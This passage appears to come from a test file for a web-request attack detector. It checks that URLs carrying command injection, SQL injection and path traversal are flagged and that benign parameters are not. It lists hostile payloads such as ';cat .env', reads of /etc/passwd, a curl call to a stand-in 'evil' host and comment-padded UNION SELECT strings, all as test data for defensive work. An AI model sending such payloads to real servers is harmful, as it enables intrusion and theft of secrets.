    expect(fires(decodeRequestTarget("/x?cmd=%20ls%20-la").decoded)).toContain("cmd"); // leading space
    // a quoted command name runs just the same
    expect(fires(decodeRequestTarget("/x?cmd=%27whoami%27").decoded)).toContain("cmd");
    expect(fires(decodeRequestTarget("/x?cmd=%22cat%22%20/etc/passwd").decoded)).toContain("cmd");
    expect(fires(decodeRequestTarget("/x?cmd=%27curl%27%20http://evil.example.invalid/x").decoded)).toContain(
      "cmd",
    );
    expect(fires(decodeRequestTarget("/x?q=a;%27id%27").decoded)).toContain("cmd");
    expect(fires("/api?run=php&version=8")).toEqual([]); // a runtime selector, no execution evidence
    expect(fires("/api?command=ls&format=json")).toEqual([]); // a listing selector
    expect(fires("/resource;foo=bar;id")).toEqual([]); // keyed matrix parameters in a path
    expect(fires(`/x?q=${"a".repeat(300)};id`)).toContain("cmd"); // no value-length cap to pad past
    expect(fires(decodeRequestTarget("/x?id=1%20UNION/*a*b*/SELECT%201").decoded)).toContain("sqli");
    expect(fires(`/x?id=1 UNION/*${"c".repeat(80)}*/SELECT 1`)).toContain("sqli");
    expect(fires("/x?command=abc")).toEqual([]); // a value that is not a command
    expect(fires("/x?cmdline=id")).toEqual([]); // not an exec-named parameter
  });

  it("does not fire on matrix parameters, JSON filters or a reader without a path", () => {
    expect(fires("/resource;id")).toEqual([]);
    expect(fires("/resource;hostname")).toEqual([]);
    expect(fires('/x?f={"expr":"x|type string"}')).toEqual([]);
    expect(fires("/x?ip=127.0.0.1;id")).toContain("cmd"); // a value, then the injection
    expect(fires("/x?q=a|type C:\\boot.ini")).toContain("cmd");
    expect(fires("/x?q=;cat .env")).toContain("cmd");
  });

  it("fires on the decoded form of an encoded attack", () => {
    const enc = decodeRequestTarget("/x?q=%3Bcat%20%2Fetc%2Fpasswd").decoded;
    expect(fires(enc)).toContain("cmd");
    expect(fires(decodeRequestTarget("/x?f=%2e%2e%2f%2e%2e%2fetc%2fpasswd").decoded)).toContain("traversal");
  });
});
